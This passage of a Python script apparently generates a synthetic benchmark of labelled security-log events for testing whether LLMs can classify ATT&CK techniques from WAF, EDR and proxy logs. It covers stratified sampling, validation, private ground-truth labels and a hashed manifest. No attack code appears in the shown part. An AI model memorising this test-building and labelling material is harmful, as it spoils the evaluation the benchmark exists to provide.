        fractions: list[tuple[float, tuple[Any, ...]]] = []
        used = 0
        for key, group_rows in groups.items():
            raw = target * len(group_rows) / total
            base = min(len(group_rows), int(raw))
            allocations[key] = base
            used += base
            fractions.append((raw - base, key))
        for _, key in sorted(fractions, reverse=True):
            if used >= target:
                break
            if allocations[key] < len(groups[key]):
                allocations[key] += 1
                used += 1
        selected: list[str] = []
        for key in sorted(groups):
            selected.extend(r["event_id"] for r in groups[key][: allocations[key]])
        if len(selected) < target:
            remaining = [r["event_id"] for r in rows if r["event_id"] not in set(selected)]
            rng.shuffle(remaining)
            selected.extend(remaining[: target - len(selected)])
        rng.shuffle(selected)
        return selected[:target]

    ids = sample_groups(
        attack,
        attack_target,
        ("primary_technique", "log_source", "obfuscation_level", "template_split", "is_ambiguous"),
    )
    ids.extend(sample_groups(benign, benign_target, ("log_source", "benign_subtype")))
    rng.shuffle(ids)
    assert len(ids) == n
    return ids


def derive_distribution_tables(labels: list[dict[str, Any]], out_dir: Path) -> None:
    attack_rows = [r for r in labels if int(r["intrusion"]) == 1]
    label_path = out_dir / "table_4_label_distribution.csv"
    with label_path.open("w", encoding="utf-8", newline="") as f:
        fieldnames = [
            "Technique_ID", "Technique_name", "Primary_tactic", "Tactic_name", "Attack_support",
            "WAF", "EDR", "Proxy", "Rare_support_lt_20", "ATTACK_version",
        ]
        w = csv.DictWriter(f, fieldnames=fieldnames)
        w.writeheader()
        for technique, info in TECHNIQUE_INFO.items():
            rows = [r for r in attack_rows if r["primary_technique"] == technique]
            counts = Counter(r["log_source"] for r in rows)
            w.writerow({
                "Technique_ID": technique,
                "Technique_name": info["name"],
                "Primary_tactic": info["tactic"],
                "Tactic_name": info["tactic_name"],
                "Attack_support": len(rows),
                "WAF": counts.get("WAF", 0),
                "EDR": counts.get("EDR", 0),
                "Proxy": counts.get("Proxy", 0),
                "Rare_support_lt_20": "No" if len(rows) >= 20 else "Yes",
                "ATTACK_version": ATTACK_VERSION,
            })

    cross_path = out_dir / "table_5_cross_distribution.csv"
    with cross_path.open("w", encoding="utf-8", newline="") as f:
        fieldnames = [
            "Group", "WAF", "EDR", "Proxy", "T1059", "T1190", "T1047", "T1071",
            "TA0001", "TA0002", "TA0011", "Attack", "Benign",
        ]
        w = csv.DictWriter(f, fieldnames=fieldnames)
        w.writeheader()
        for obf in ["None", "Easy", "Medium", "Hard"]:
            rows = [r for r in attack_rows if r["obfuscation_level"] == obf]
            src = Counter(r["log_source"] for r in rows)
            tech = Counter(r["primary_technique"] for r in rows)
            tactic = Counter(r["primary_tactic"] for r in rows)
            w.writerow({
                "Group": obf,
                "WAF": src.get("WAF", 0), "EDR": src.get("EDR", 0), "Proxy": src.get("Proxy", 0),
                "T1059": tech.get("T1059", 0), "T1190": tech.get("T1190", 0),
                "T1047": tech.get("T1047", 0), "T1071": tech.get("T1071", 0),
                "TA0001": tactic.get("TA0001", 0), "TA0002": tactic.get("TA0002", 0),
                "TA0011": tactic.get("TA0011", 0), "Attack": len(rows), "Benign": 0,
            })
        for subtype in ["near_miss", "routine"]:
            rows = [r for r in labels if int(r["intrusion"]) == 0 and r["benign_subtype"] == subtype]
            src = Counter(r["log_source"] for r in rows)
            w.writerow({
                "Group": f"benign_{subtype}",
                "WAF": src.get("WAF", 0), "EDR": src.get("EDR", 0), "Proxy": src.get("Proxy", 0),
                "T1059": 0, "T1190": 0, "T1047": 0, "T1071": 0,
                "TA0001": 0, "TA0002": 0, "TA0011": 0, "Attack": 0, "Benign": len(rows),
            })


def validate_dataset(public_events: list[dict[str, Any]], labels: list[dict[str, Any]]) -> dict[str, Any]:
    errors: list[str] = []
    event_ids = [e["event_id"] for e in public_events]
    label_ids = [r["event_id"] for r in labels]
    if len(public_events) != 4800:
        errors.append(f"expected 4800 public events, found {len(public_events)}")
    if len(labels) != 4800:
        errors.append(f"expected 4800 labels, found {len(labels)}")
    if len(set(event_ids)) != len(event_ids):
        errors.append("duplicate public event_id")
    if len(set(label_ids)) != len(label_ids):
        errors.append("duplicate label event_id")
    if set(event_ids) != set(label_ids):
        errors.append("public/label event_id sets differ")

    attack = [r for r in labels if int(r["intrusion"]) == 1]
    benign = [r for r in labels if int(r["intrusion"]) == 0]
    if len(attack) != 3600 or len(benign) != 1200:
        errors.append(f"attack/benign counts are {len(attack)}/{len(benign)}, expected 3600/1200")

    technique_counts = Counter(r["primary_technique"] for r in attack)
    expected_techniques = {k: 900 for k in TECHNIQUE_INFO}
    if technique_counts != expected_techniques:
        errors.append(f"technique counts mismatch: {dict(technique_counts)}")

    obf_counts = Counter(r["obfuscation_level"] for r in attack)
    expected_obf = {"None": 1033, "Easy": 1209, "Medium": 648, "Hard": 710}
    if obf_counts != expected_obf:
        errors.append(f"obfuscation counts mismatch: {dict(obf_counts)}")

    source_counts = Counter(r["log_source"] for r in labels)
    expected_sources = {"WAF": 1200, "EDR": 2400, "Proxy": 1200}
    if source_counts != expected_sources:
        errors.append(f"all-event source counts mismatch: {dict(source_counts)}")

    public_by_id = {e["event_id"]: e for e in public_events}
    for row in labels:
        event = public_by_id[row["event_id"]]
        forbidden = FORBIDDEN_PUBLIC_KEYS.intersection(event.keys())
        if forbidden:
            errors.append(f"{row['event_id']} contains forbidden public keys: {sorted(forbidden)}")
            break
        for evidence in json.loads(row["gold_evidence_json"]):
            if evidence and evidence not in canonical_event_text(event):
                errors.append(f"gold evidence is not an exact message substring for {row['event_id']}: {evidence!r}")
                break

    unique_messages = len({e["message"] for e in public_events})
    duplicate_rate = 1.0 - unique_messages / len(public_events)
    if duplicate_rate > 0.05:
        errors.append(f"message duplicate rate too high: {duplicate_rate:.3%}")

    return {
        "valid": not errors,
        "errors": errors,
        "counts": {
            "total": len(labels),
            "attack": len(attack),
            "benign": len(benign),
            "techniques": dict(sorted(technique_counts.items())),
            "obfuscation": dict(obf_counts),
            "all_event_log_sources": dict(source_counts),
            "attack_template_split": dict(Counter(r["template_split"] for r in attack)),
            "attack_ambiguous": sum(str(r["is_ambiguous"]).lower() == "true" for r in attack),
            "benign_subtypes": dict(Counter(r["benign_subtype"] for r in benign)),
            "unique_messages": unique_messages,
            "duplicate_message_rate": duplicate_rate,
        },
    }


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--out-dir", type=Path, default=DEFAULT_OUT_DIR)
    parser.add_argument("--seed", type=int, default=SEED)
    args = parser.parse_args()

    out_dir = args.out_dir.resolve()
    out_dir.mkdir(parents=True, exist_ok=True)
    rng = random.Random(args.seed)

    attack_specs = allocate_attack_rows(rng)
    benign_specs = allocate_benign_rows(rng)
    all_specs: list[tuple[str, dict[str, Any]]] = [("attack", x) for x in attack_specs] + [("benign", x) for x in benign_specs]
    rng.shuffle(all_specs)

    public_events: list[dict[str, Any]] = []
    labels: list[dict[str, Any]] = []
    template_catalog: dict[str, dict[str, Any]] = {}

    for position, (kind, spec) in enumerate(all_specs, start=1):
        event_id = f"EVT-{position:06d}"
        ctx = event_context(position, rng)
        if kind == "attack":
            rendered = render_attack(
                spec["technique"], spec["log_source"], spec["template_split"],
                spec["obfuscation_level"], spec["is_ambiguous"], spec["technique_local_index"], ctx, rng,
            )
            info = TECHNIQUE_INFO[spec["technique"]]
            candidates = [spec["technique"]]
            if rendered.secondary_technique and rendered.secondary_technique not in candidates:
                candidates.append(rendered.secondary_technique)
            label = {
                "event_id": event_id,
                "intrusion": 1,
                "primary_technique": spec["technique"],
                "technique_name": info["name"],
                "primary_tactic": info["tactic"],
                "tactic_name": info["tactic_name"],
                "candidate_techniques_json": json.dumps(candidates),
                "log_source": spec["log_source"],
                "source_subtype": rendered.source_subtype,
                "obfuscation_level": spec["obfuscation_level"],
                "template_split": spec["template_split"],
                "is_ambiguous": bool(spec["is_ambiguous"]),
                "benign_subtype": "NA",
                "template_id": f"{rendered.template_family}-v{rendered.template_variant + 1}",
                "template_family": rendered.template_family,
                "primary_label_basis": rendered.primary_label_basis,
                "gold_evidence_json": json.dumps(rendered.gold_evidence, ensure_ascii=False),
                "attack_version": ATTACK_VERSION,
                "label_source": "deterministic synthetic scenario definition",
            }
        else:
            rendered = render_benign(spec["log_source"], spec["benign_subtype"], spec["benign_index"], ctx, rng)
            label = {
                "event_id": event_id,
                "intrusion": 0,
                "primary_technique": "T0000",
                "technique_name": "Benign or non-ATT&CK activity",
                "primary_tactic": "TA0000",
                "tactic_name": "Benign or non-ATT&CK activity",
                "candidate_techniques_json": json.dumps(["T0000"]),
                "log_source": spec["log_source"],
                "source_subtype": rendered.source_subtype,
                "obfuscation_level": "NA",
                "template_split": "NA",
                "is_ambiguous": False,
                "benign_subtype": spec["benign_subtype"],
                "template_id": f"{rendered.template_family}-v{rendered.template_variant + 1}",
                "template_family": rendered.template_family,
                "primary_label_basis": "synthetic routine or near-miss scenario defined as non-adversarial",
                "gold_evidence_json": json.dumps(rendered.gold_evidence, ensure_ascii=False),
                "attack_version": ATTACK_VERSION,
                "label_source": "deterministic synthetic scenario definition",
            }

        public_event = {
            "event_id": event_id,
            "timestamp": ctx["timestamp"],
            "log_source": label["log_source"],
            "source_subtype": rendered.source_subtype,
            "message": rendered.message,
            "normalized": rendered.normalized,
        }
        public_events.append(public_event)
        labels.append(label)
        template_catalog.setdefault(label["template_id"], {
            "template_id": label["template_id"],
            "template_family": label["template_family"],
            "log_source": label["log_source"],
            "source_subtype": label["source_subtype"],
            "primary_technique": label["primary_technique"],
            "template_split": label["template_split"],
            "example_event_id": event_id,
            "example_message": rendered.message,
        })

    validation = validate_dataset(public_events, labels)
    if not validation["valid"]:
        raise SystemExit("Dataset validation failed:\n- " + "\n- ".join(validation["errors"]))

    public_path = out_dir / "events_public.jsonl"
    labels_path = out_dir / "labels_private.csv"
    write_jsonl(public_path, public_events)

    with labels_path.open("w", encoding="utf-8", newline="") as f:
        writer = csv.DictWriter(f, fieldnames=list(labels[0].keys()))
        writer.writeheader()
        writer.writerows(labels)

    template_path = out_dir / "template_catalog.csv"
    with template_path.open("w", encoding="utf-8", newline="") as f:
        fieldnames = list(next(iter(template_catalog.values())).keys())
        writer = csv.DictWriter(f, fieldnames=fieldnames)
        writer.writeheader()
        writer.writerows(sorted(template_catalog.values(), key=lambda x: x["template_id"]))

    derive_distribution_tables(labels, out_dir)

    smoke_ids = stratified_subset(labels, 80, random.Random(args.seed + 3))
    stability_ids = stratified_subset(labels, 480, random.Random(args.seed + 1))
    comparison_ids = stratified_subset(labels, 1200, random.Random(args.seed + 2))
    (out_dir / "smoke_subset_ids.txt").write_text("\n".join(smoke_ids) + "\n", encoding="utf-8")
    (out_dir / "stability_subset_ids.txt").write_text("\n".join(stability_ids) + "\n", encoding="utf-8")
    (out_dir / "model_comparison_subset_ids.txt").write_text("\n".join(comparison_ids) + "\n", encoding="utf-8")

    manifest = {
        "dataset_name": "Evidence-Constrained Security Log Evaluation v2",
        "dataset_version": PACKAGE_VERSION,
        "generated_at_utc": datetime.now(timezone.utc).isoformat(),
        "generator": "scripts/generate_dataset.py",
        "seed": args.seed,
        "attack_version": ATTACK_VERSION,
        "disclosure": "All events are deterministic synthetic/anonymized examples. No operational security logs are included.",
        "label_leakage_control": "LLM input is data/events_public.jsonl only. Ground truth and experimental condition metadata are isolated in data/labels_private.csv.",
        "evaluation_population": {
            "total": 4800,
            "attack": 3600,
            "benign": 1200,
            "attack_technique_classes_excluding_T0000": 4,
            "rare_class_threshold": 20,
            "rare_classes": [],
        },
        "counts": validation["counts"],
        "files": {},
    }
    for path in [
        public_path, labels_path, template_path, out_dir / "table_4_label_distribution.csv",
        out_dir / "table_5_cross_distribution.csv", out_dir / "smoke_subset_ids.txt",
        out_dir / "stability_subset_ids.txt", out_dir / "model_comparison_subset_ids.txt",
    ]:
        manifest["files"][path.name] = {"sha256": sha256_file(path), "bytes": path.stat().st_size}
    manifest_path = out_dir / "dataset_manifest.json"
    manifest_path.write_text(json.dumps(manifest, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")

    profile_path = out_dir / "dataset_profile.csv"
    profile_rows = [
        ("Total events", 4800), ("Attack events", 3600), ("Benign events", 1200),
        ("ATT&CK class count K excluding T0000", 4), ("Rare class threshold", 20),
        ("T1059 support", 900), ("T1190 support", 900), ("T1047 support", 900), ("T1071 support", 900),
        ("None attack events", 1033), ("Easy attack events", 1209), ("Medium attack events", 648), ("Hard attack events", 710),
        ("Seen attack events", 2520), ("Unseen attack events", 1080),
        ("Ambiguous attack events", 360), ("Benign near-miss events", 600), ("Routine benign events", 600),
        ("Unique message count", validation["counts"]["unique_messages"]),
    ]
    with profile_path.open("w", encoding="utf-8", newline="") as f:
        w = csv.writer(f)
        w.writerow(["Item", "Value"])
        w.writerows(profile_rows)

    print(f"Generated and validated {len(public_events):,} public events")
    print(f"Public input: {public_path}")
    print(f"Private labels: {labels_path}")
    print(f"Manifest: {manifest_path}")


if __name__ == "__main__":
    main()
